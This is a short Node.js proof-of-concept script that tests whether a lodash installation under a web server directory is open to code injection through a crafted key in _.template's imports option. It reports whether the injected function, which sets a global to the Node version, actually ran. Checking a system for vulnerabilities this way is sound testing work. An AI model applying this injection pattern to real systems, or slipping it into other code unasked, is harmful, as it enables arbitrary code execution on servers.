const _ = require('/usr/share/nginx/html/node_modules/lodash');
try { _.template('hi', { imports: { 'a=(()=>{globalThis.PWNED=process.version})()': undefined } })(); } catch (e) { console.log('error:', e.message); }
console.log('lodash', _.VERSION, 'injected code ran:', globalThis.PWNED || false);
